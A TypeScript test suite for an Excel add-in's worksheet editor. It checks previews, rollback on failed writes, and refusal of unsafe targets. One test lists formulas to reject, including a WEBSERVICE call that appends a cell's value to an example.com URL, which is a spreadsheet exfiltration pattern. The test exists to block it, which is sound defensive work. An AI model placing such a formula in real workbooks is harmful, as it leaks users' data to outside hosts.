import { describe, expect, it } from 'vitest';
import type { ExcelWorkbookAdapter } from '@/features/excel-workbook/host/workbook-adapter';
import { createWorksheetDeletions } from '@/features/excel-workbook/tools/worksheet-edit/lib/worksheet-deletions';
import { createWorksheetEditor } from '@/features/excel-workbook/tools/worksheet-edit/lib/worksheet-editor';
import type { WorksheetEdit } from '@/features/excel-workbook/tools/worksheet-edit/model/worksheet-edit';

interface FakeCell {
  formula: string | number | boolean;
  value: string | number | boolean;
  /** Defaults to a formula string that differs from its value. */
  isFormula?: boolean;
}

const isFormula = (cell: FakeCell) =>
  cell.isFormula ??
  (typeof cell.formula === 'string' &&
    cell.formula.startsWith('=') &&
    cell.formula !== cell.value);

interface FakeSheet {
  name: string;
  visibility: string;
  protected: boolean;
  cells: Map<string, FakeCell>;
  widths: Map<number, number>;
  id?: string;
  merged?: Set<string>;
  spill?: Set<string>;
  tables?: {
    id: string;
    row: number;
    col: number;
    rows: number;
    cols: number;
  }[];
}

const EMPTY: FakeCell = { formula: '', value: '' };

function columnIndex(letters: string): number {
  return [...letters].reduce((n, l) => n * 26 + l.charCodeAt(0) - 64, 0) - 1;
}

function letter(index: number): string {
  return String.fromCharCode(65 + index);
}

function parseRange(address: string) {
  const [first, last = first] = address.split(':');
  const parse = (ref: string) => {
    const [, col, row] = /^([A-Z]+)(\d*)$/.exec(ref) ?? [];
    return { col: columnIndex(col), row: row ? Number(row) - 1 : 0 };
  };
  const a = parse(first);
  const b = parse(last);
  return {
    row: a.row,
    col: a.col,
    rows: b.row - a.row + 1,
    cols: b.col - a.col + 1,
  };
}

function storeCell(input: unknown): FakeCell {
  if (typeof input === 'string' && input.startsWith("'")) {
    return { formula: input.slice(1), value: input.slice(1), isFormula: false };
  }
  if (typeof input === 'string' && input.startsWith('=')) {
    return { formula: input, value: 0, isFormula: true };
  }
  return {
    formula: input as FakeCell['formula'],
    value: input as FakeCell['value'],
  };
}

function keysIn(row: number, col: number, rows: number, cols: number) {
  return Array.from({ length: rows * cols }, (_, i) => {
    return `${row + Math.floor(i / cols)}:${col + (i % cols)}`;
  });
}

function overlaps(
  t: { row: number; col: number; rows: number; cols: number },
  row: number,
  col: number,
  rows: number,
  cols: number,
) {
  return (
    t.row < row + rows &&
    row < t.row + t.rows &&
    t.col < col + cols &&
    col < t.col + t.cols
  );
}

function fakeWorkbook(sheets: FakeSheet[]) {
  const state = {
    failNextWriteSync: false,
    pendingWrite: false,
    log: [] as string[],
    onDeleted: undefined as
      ((event: { worksheetId: string }) => Promise<void>) | undefined,
  };
  const grid = (
    sheet: FakeSheet,
    row: number,
    col: number,
    rows: number,
    cols: number,
    pick: (c: FakeCell) => unknown,
  ) =>
    Array.from({ length: rows }, (_, r) =>
      Array.from({ length: cols }, (_, c) =>
        pick(sheet.cells.get(`${row + r}:${col + c}`) ?? EMPTY),
      ),
    );
  const write = (
    sheet: FakeSheet,
    row: number,
    col: number,
    input: unknown[][],
    kind: 'formulas' | 'values',
  ) => {
    state.pendingWrite = true;
    state.log.push('write');
    input.forEach((cells, r) =>
      cells.forEach((cell, c) => {
        if (cell === null) return;
        sheet.cells.set(
          `${row + r}:${col + c}`,
          kind === 'values'
            ? { formula: cell as boolean, value: cell as boolean }
            : storeCell(cell),
        );
      }),
    );
  };
  const columnFormat = (sheet: FakeSheet, col: number, cols: number) => ({
    load: () => undefined,
    get columnWidth() {
      return sheet.widths.get(col) ?? 48;
    },
    set columnWidth(width: number) {
      state.pendingWrite = true;
      for (let i = col; i < col + cols; i += 1) sheet.widths.set(i, width);
    },
    autofitColumns: () => {
      state.pendingWrite = true;
      state.log.push('autofit');
      for (let i = col; i < col + cols; i += 1) sheet.widths.set(i, 77);
    },
  });
  const rangeOf = (
    sheet: FakeSheet,
    row: number,
    col: number,
    rows: number,
    cols: number,
  ): Record<string, unknown> => ({
    load: () => undefined,
    address: `${sheet.name}!${letter(col)}${row + 1}:${letter(col + cols - 1)}${row + rows}`,
    rowIndex: row,
    columnIndex: col,
    rowCount: rows,
    columnCount: cols,
    get formulas() {
      return grid(sheet, row, col, rows, cols, (c) => c.formula);
    },
    set formulas(input: unknown[][]) {
      write(sheet, row, col, input, 'formulas');
    },
    get values() {
      return grid(sheet, row, col, rows, cols, (c) => c.value);
    },
    set values(input: unknown[][]) {
      write(sheet, row, col, input, 'values');
    },
    get text() {
      return grid(sheet, row, col, rows, cols, (c) => String(c.value));
    },
    format: columnFormat(sheet, col, cols),
    get hasSpill() {
      return keysIn(row, col, rows, cols).some(
        (key) =>
          sheet.spill?.has(key) ||
          String(sheet.cells.get(key)?.formula).startsWith('=SEQUENCE('),
      );
    },
    getSpecialCellsOrNullObject: () => {
      const items = keysIn(row, col, rows, cols)
        .filter((key) => {
          const cell = sheet.cells.get(key);
          return cell !== undefined && isFormula(cell);
        })
        .map((key) => {
          const [r, c] = key.split(':').map(Number);
          return { rowIndex: r, columnIndex: c, rowCount: 1, columnCount: 1 };
        });
      return {
        isNullObject: items.length === 0,
        areas: { items, load: () => undefined },
        load: () => undefined,
      };
    },
    getMergedAreasOrNullObject: () => ({
      load: () => undefined,
      isNullObject: !keysIn(row, col, rows, cols).some((key) =>
        sheet.merged?.has(key),
      ),
    }),
    getTables: () => ({
      load: () => undefined,
      items: (sheet.tables ?? [])
        .filter((t) => overlaps(t, row, col, rows, cols))
        .map((t) => ({
          id: t.id,
          getRange: () => rangeOf(sheet, t.row, t.col, t.rows, t.cols),
        })),
    }),
  });
  const worksheetOf = (sheet: FakeSheet) => ({
    load: () => undefined,
    isNullObject: false,
    get id() {
      return sheet.id ?? `id-${sheet.name}`;
    },
    get name() {
      return sheet.name;
    },
    set name(name: string) {
      state.pendingWrite = true;
      sheet.name = name;
    },
    get visibility() {
      return sheet.visibility;
    },
    protection: {
      load: () => undefined,
      get protected() {
        return sheet.protected;
      },
    },
    getRange: (address: string) => {
      const { row, col, rows, cols } = parseRange(address);
      return rangeOf(sheet, row, col, rows, cols);
    },
    getRangeByIndexes: (row: number, col: number, rows: number, cols: number) =>
      rangeOf(sheet, row, col, rows, cols),
  });
  const context = {
    workbook: {
      worksheets: {
        onDeleted: {
          add: (handler: (event: { worksheetId: string }) => Promise<void>) => {
            state.onDeleted = handler;
          },
        },
        getItemOrNullObject: (key: string) => {
          const sheet = sheets.find(
            (s) =>
              (s.id ?? `id-${s.name}`) === key ||
              s.name.toLowerCase() === key.toLowerCase(),
          );
          return sheet
            ? worksheetOf(sheet)
            : { load: () => undefined, isNullObject: true };
        },
      },
    },
    sync: () => {
      state.log.push('sync');
      if (state.pendingWrite && state.failNextWriteSync) {
        state.failNextWriteSync = false;
        state.pendingWrite = false;
        return Promise.reject(new Error('InvalidArgument'));
      }
      state.pendingWrite = false;
      return Promise.resolve();
    },
  } as unknown as Excel.RequestContext;
  const adapter: ExcelWorkbookAdapter = {
    runRead: async (operation) => {
      const loaded = await operation.loadMetadata(context);
      await context.sync();
      await operation.validateMetadata(loaded);
      await operation.loadData(loaded);
      await context.sync();
      return operation.project(loaded);
    },
    runWrite: async (operation) => {
      const result = await operation(context);
      await context.sync();
      return result;
    },
  };
  return { adapter, state };
}

function overviewSheet(): FakeSheet {
  return {
    name: 'Overview',
    visibility: 'Visible',
    protected: false,
    cells: new Map([
      ['5:3', { formula: 'Planning', value: 'Planning' }],
      ['5:4', { formula: 42, value: 42 }],
      ['5:5', { formula: '=E6*2', value: 84 }],
    ]),
    widths: new Map([
      [3, 48],
      [4, 48],
    ]),
  };
}

const EDIT: WorksheetEdit = {
  worksheetName: 'Overview',
  cells: { address: 'D6:F6', values: [['00123', 42, '=E6*3']] },
  columnWidths: [{ columns: 'D:E', width: 96 }],
  newName: 'Overview 2026',
};

function cellsOf(sheet: FakeSheet) {
  return ['5:3', '5:4', '5:5'].map((key) => sheet.cells.get(key)?.formula);
}

const supported = () => true;

describe('createWorksheetEditor', () => {
  it('previews only the cells that change and writes nothing before Apply', async () => {
    const sheet = overviewSheet();
    const { adapter } = fakeWorkbook([sheet]);

    const result = await createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    ).prepare(EDIT);

    expect(result).toMatchObject({
      ok: true,
      prepared: {
        preview: {
          worksheetName: 'Overview',
          cellChanges: [
            { address: 'D6', before: 'Planning', after: '00123' },
            { address: 'F6', before: '=E6*2', after: '=E6*3' },
          ],
          columnWidths: [{ columns: 'D:E', width: 96 }],
          newName: 'Overview 2026',
        },
      },
    });
    expect(cellsOf(sheet)).toEqual(['Planning', 42, '=E6*2']);
    expect(sheet.name).toBe('Overview');
  });

  it('applies cells as typed, column widths and the new name after Apply', async () => {
    const sheet = overviewSheet();
    const { adapter } = fakeWorkbook([sheet]);
    const editor = createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    );
    const prepared = await editor.prepare(EDIT);
    if (!prepared.ok) throw new Error(prepared.code);

    const result = await editor.apply(prepared.prepared);

    expect(result).toEqual({ ok: true, worksheetName: 'Overview 2026' });
    expect(cellsOf(sheet)).toEqual(['00123', 42, '=E6*3']);
    expect(sheet.cells.get('5:3')?.value).toBe('00123');
    expect([...sheet.widths]).toEqual([
      [3, 96],
      [4, 96],
    ]);
    expect(sheet.name).toBe('Overview 2026');
  });

  it('refuses to apply when the reviewed cells changed, and writes nothing', async () => {
    const sheet = overviewSheet();
    const { adapter } = fakeWorkbook([sheet]);
    const editor = createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    );
    const prepared = await editor.prepare(EDIT);
    if (!prepared.ok) throw new Error(prepared.code);
    sheet.cells.set('5:4', { formula: 43, value: 43 });

    const result = await editor.apply(prepared.prepared);

    expect(result).toEqual({ ok: false, code: 'target_changed' });
    expect(cellsOf(sheet)).toEqual(['Planning', 43, '=E6*2']);
    expect(sheet.name).toBe('Overview');
    expect(sheet.widths.get(3)).toBe(48);
  });

  it('restores cells, column widths and the name when Excel rejects the write', async () => {
    const sheet = overviewSheet();
    const { adapter, state } = fakeWorkbook([sheet]);
    const editor = createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    );
    const prepared = await editor.prepare(EDIT);
    if (!prepared.ok) throw new Error(prepared.code);
    state.failNextWriteSync = true;

    const result = await editor.apply(prepared.prepared);

    expect(result).toEqual({ ok: false, code: 'write_failed' });
    expect(cellsOf(sheet)).toEqual(['Planning', 42, '=E6*2']);
    expect(sheet.cells.get('5:3')?.value).toBe('Planning');
    expect(sheet.widths.get(3)).toBe(48);
    expect(sheet.name).toBe('Overview');
  });

  it("applies when only a volatile formula's value changed since Review", async () => {
    const sheet = overviewSheet();
    sheet.cells.set('5:5', { formula: '=NOW()', value: 46000.1 });
    const { adapter } = fakeWorkbook([sheet]);
    const editor = createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    );
    const prepared = await editor.prepare({
      worksheetName: 'Overview',
      cells: { address: 'D6:F6', values: [['Infrastructure', 42, '=NOW()']] },
    });
    if (!prepared.ok) throw new Error(prepared.code);
    sheet.cells.set('5:5', { formula: '=NOW()', value: 46000.2 });

    const result = await editor.apply(prepared.prepared);

    expect(result).toEqual({ ok: true, worksheetName: 'Overview' });
    expect(cellsOf(sheet)).toEqual(['Infrastructure', 42, '=NOW()']);
  });

  it('restores text that starts with = as text, not as a formula', async () => {
    const sheet = overviewSheet();
    sheet.cells.set('5:3', { formula: '=draft', value: '=draft' });
    const { adapter, state } = fakeWorkbook([sheet]);
    const editor = createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    );
    const prepared = await editor.prepare(EDIT);
    if (!prepared.ok) throw new Error(prepared.code);
    state.failNextWriteSync = true;

    await editor.apply(prepared.prepared);

    expect(sheet.cells.get('5:3')).toMatchObject({
      formula: '=draft',
      value: '=draft',
      isFormula: false,
    });
  });

  it('never applies to a replacement worksheet that took the reviewed name', async () => {
    const sheets = [overviewSheet()];
    const { adapter } = fakeWorkbook(sheets);
    const editor = createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    );
    const prepared = await editor.prepare(EDIT);
    if (!prepared.ok) throw new Error(prepared.code);
    sheets[0] = { ...overviewSheet(), id: 'id-replacement' };

    const result = await editor.apply(prepared.prepared);

    expect(result).toEqual({ ok: false, code: 'worksheet_missing' });
    expect(cellsOf(sheets[0])).toEqual(['Planning', 42, '=E6*2']);
  });

  it('refuses when the reviewed worksheet was deleted, even if Excel reuses its ID', async () => {
    const sheet = overviewSheet();
    const { adapter, state } = fakeWorkbook([sheet]);
    const editor = createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    );
    const prepared = await editor.prepare(EDIT);
    if (!prepared.ok) throw new Error(prepared.code);
    await state.onDeleted?.({ worksheetId: 'id-Overview' });

    const result = await editor.apply(prepared.prepared);

    expect(result).toEqual({ ok: false, code: 'target_changed' });
    expect(sheet.name).toBe('Overview');
  });

  it('refuses when a requested column width changed after a review that showed no width change', async () => {
    const sheet = overviewSheet();
    const { adapter } = fakeWorkbook([sheet]);
    const editor = createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    );
    const prepared = await editor.prepare({
      worksheetName: 'Overview',
      columnWidths: [{ columns: 'D', width: 48 }],
      newName: 'Overview 2026',
    });
    if (!prepared.ok) throw new Error(prepared.code);
    expect(prepared.prepared.preview.columnWidths).toEqual([]);
    sheet.widths.set(3, 60);

    const result = await editor.apply(prepared.prepared);

    expect(result).toEqual({ ok: false, code: 'target_changed' });
    expect(sheet.widths.get(3)).toBe(60);
    expect(sheet.name).toBe('Overview');
  });

  it('restores a formula whose result equals its own text as a formula', async () => {
    const sheet = overviewSheet();
    sheet.cells.set('5:3', { formula: '=B1', value: '=B1', isFormula: true });
    const { adapter, state } = fakeWorkbook([sheet]);
    const editor = createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    );
    const prepared = await editor.prepare(EDIT);
    if (!prepared.ok) throw new Error(prepared.code);
    state.failNextWriteSync = true;

    await editor.apply(prepared.prepared);

    expect(sheet.cells.get('5:3')).toMatchObject({
      formula: '=B1',
      isFormula: true,
    });
  });

  it.each(['Q1/Q2', "Budget'", 'History', 'A'.repeat(32)])(
    'refuses the resolved new name %s, which Excel would reject',
    async (newName) => {
      const { adapter } = fakeWorkbook([overviewSheet()]);

      const result = await createWorksheetEditor(
        adapter,
        supported,
        createWorksheetDeletions(),
      ).prepare({ worksheetName: 'Overview', newName });

      expect(result).toEqual({ ok: false, code: 'name_invalid' });
    },
  );

  it('refuses every edit on hosts below ExcelApi 1.7', async () => {
    const { adapter } = fakeWorkbook([overviewSheet()]);

    const result = await createWorksheetEditor(
      adapter,
      () => false,
      createWorksheetDeletions(),
    ).prepare({ worksheetName: 'Overview', newName: 'Overview 2026' });

    expect(result).toEqual({ ok: false, code: 'target_unsupported' });
  });

  it('refuses a new name another worksheet already uses', async () => {
    const { adapter } = fakeWorkbook([
      overviewSheet(),
      { ...overviewSheet(), name: 'Archive', cells: new Map() },
    ]);

    const result = await createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    ).prepare({
      worksheetName: 'Overview',
      newName: 'archive',
    });

    expect(result).toEqual({ ok: false, code: 'name_taken' });
  });

  it('allows a rename that only changes the letter case', async () => {
    const sheet = overviewSheet();
    const { adapter } = fakeWorkbook([sheet]);
    const editor = createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    );
    const prepared = await editor.prepare({
      worksheetName: 'Overview',
      newName: 'OVERVIEW',
    });
    if (!prepared.ok) throw new Error(prepared.code);

    await editor.apply(prepared.prepared);

    expect(sheet.name).toBe('OVERVIEW');
  });

  it('reports an edit the worksheet already matches instead of writing again', async () => {
    const sheet = overviewSheet();
    const { adapter } = fakeWorkbook([sheet]);
    const editor = createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    );
    const first = await editor.prepare(EDIT);
    if (!first.ok) throw new Error(first.code);
    await editor.apply(first.prepared);

    const again = await editor.prepare({
      ...EDIT,
      worksheetName: 'Overview 2026',
    });

    expect(again).toEqual({ ok: false, code: 'no_changes' });
  });

  it.each([
    [{ visibility: 'Hidden' }, 'worksheet_hidden'],
    [{ protected: true }, 'worksheet_protected'],
  ])('refuses a worksheet with %j', async (overrides, code) => {
    const { adapter } = fakeWorkbook([{ ...overviewSheet(), ...overrides }]);

    const result = await createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    ).prepare(EDIT);

    expect(result).toEqual({ ok: false, code });
  });

  it('refuses a worksheet ID in place of its name, so the card cannot target another worksheet', async () => {
    const { adapter } = fakeWorkbook([
      overviewSheet(),
      { ...overviewSheet(), name: 'Payroll', cells: new Map() },
    ]);

    const result = await createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    ).prepare({ ...EDIT, worksheetName: 'id-Payroll' });

    expect(result).toEqual({ ok: false, code: 'worksheet_missing' });
  });

  it('refuses a missing worksheet', async () => {
    const { adapter } = fakeWorkbook([overviewSheet()]);

    const result = await createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    ).prepare({
      ...EDIT,
      worksheetName: 'Budget',
    });

    expect(result).toEqual({ ok: false, code: 'worksheet_missing' });
  });
});

describe('createWorksheetEditor cell target safety', () => {
  const cellEdit = (
    address: string,
    values: WorksheetEdit['cells'],
  ): WorksheetEdit => ({
    worksheetName: 'Overview',
    cells: values ?? { address, values: [['Infrastructure']] },
  });

  it.each([
    ['another worksheet', '=Salaries!B2'],
    ['a table', '=SUM(Pay[Amount])'],
    ['a defined name', '=TotalPay*2'],
    ['the web', '=WEBSERVICE("https://example.com/?q="&E6)'],
  ])(
    'refuses a formula reaching %s, which could expose or send data nobody reviewed',
    async (_target, formula) => {
      const { adapter, state } = fakeWorkbook([overviewSheet()]);

      const result = await createWorksheetEditor(
        adapter,
        supported,
        createWorksheetDeletions(),
      ).prepare(cellEdit('D6', { address: 'D6', values: [[formula]] }));

      expect(result).toEqual({ ok: false, code: 'formula_unsupported' });
      expect(state.log).not.toContain('write');
    },
  );

  it('refuses cells in a merged area, which Excel would write beyond the grid', async () => {
    const sheet = { ...overviewSheet(), merged: new Set(['5:3', '5:4']) };
    const { adapter, state } = fakeWorkbook([sheet]);

    const result = await createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    ).prepare(cellEdit('D6', undefined));

    expect(result).toEqual({ ok: false, code: 'target_unsafe' });
    expect(state.log).not.toContain('write');
  });

  it('refuses cells that are part of a dynamic-array spill', async () => {
    const sheet = { ...overviewSheet(), spill: new Set(['5:3']) };
    const { adapter } = fakeWorkbook([sheet]);

    const result = await createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    ).prepare(cellEdit('D6', undefined));

    expect(result).toEqual({ ok: false, code: 'target_spill' });
  });

  it('restores the cells when a written formula starts spilling', async () => {
    const sheet = overviewSheet();
    const { adapter } = fakeWorkbook([sheet]);
    const editor = createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    );
    const prepared = await editor.prepare(
      cellEdit('D6', { address: 'D6', values: [['=SEQUENCE(5)']] }),
    );
    if (!prepared.ok) throw new Error(prepared.code);

    const result = await editor.apply(prepared.prepared);

    expect(result).toEqual({ ok: false, code: 'target_spill' });
    expect(cellsOf(sheet)).toEqual(['Planning', 42, '=E6*2']);
  });

  it('refuses a formula written into a table, which Excel fills down the column', async () => {
    const sheet = {
      ...overviewSheet(),
      tables: [{ id: 't1', row: 4, col: 3, rows: 4, cols: 3 }],
    };
    const { adapter } = fakeWorkbook([sheet]);
    const editor = createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    );

    const formula = await editor.prepare(
      cellEdit('F6', { address: 'F6', values: [['=E6*3']] }),
    );
    const constant = await editor.prepare(cellEdit('D6', undefined));

    expect(formula).toEqual({ ok: false, code: 'target_unsafe' });
    expect(constant.ok).toBe(true);
  });

  it('refuses cells next to a table that Excel could extend over them', async () => {
    const sheet = {
      ...overviewSheet(),
      tables: [{ id: 't1', row: 0, col: 3, rows: 5, cols: 3 }],
    };
    const { adapter } = fakeWorkbook([sheet]);

    const result = await createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    ).prepare(cellEdit('D6', undefined));

    expect(result).toEqual({ ok: false, code: 'target_unsafe' });
  });

  it('refuses cell edits on hosts below ExcelApi 1.13 but still renames', async () => {
    const sheet = overviewSheet();
    const { adapter } = fakeWorkbook([sheet]);
    const editor = createWorksheetEditor(
      adapter,
      (version) => version !== '1.13',
      createWorksheetDeletions(),
    );

    const cells = await editor.prepare(cellEdit('D6', undefined));
    const rename = await editor.prepare({
      worksheetName: 'Overview',
      newName: 'Overview 2026',
    });

    expect(cells).toEqual({ ok: false, code: 'target_unsupported' });
    expect(rename.ok).toBe(true);
  });

  it('autofits only after the new cell contents reached Excel', async () => {
    const sheet = overviewSheet();
    const { adapter, state } = fakeWorkbook([sheet]);
    const editor = createWorksheetEditor(
      adapter,
      supported,
      createWorksheetDeletions(),
    );
    const prepared = await editor.prepare({
      worksheetName: 'Overview',
      cells: { address: 'D6', values: [['A much longer department name']] },
      columnWidths: [{ columns: 'D', autofit: true }],
    });
    if (!prepared.ok) throw new Error(prepared.code);
    state.log.length = 0;

    await editor.apply(prepared.prepared);

    const write = state.log.indexOf('write');
    expect(state.log.indexOf('sync', write)).toBeLessThan(
      state.log.indexOf('autofit'),
    );
  });
});
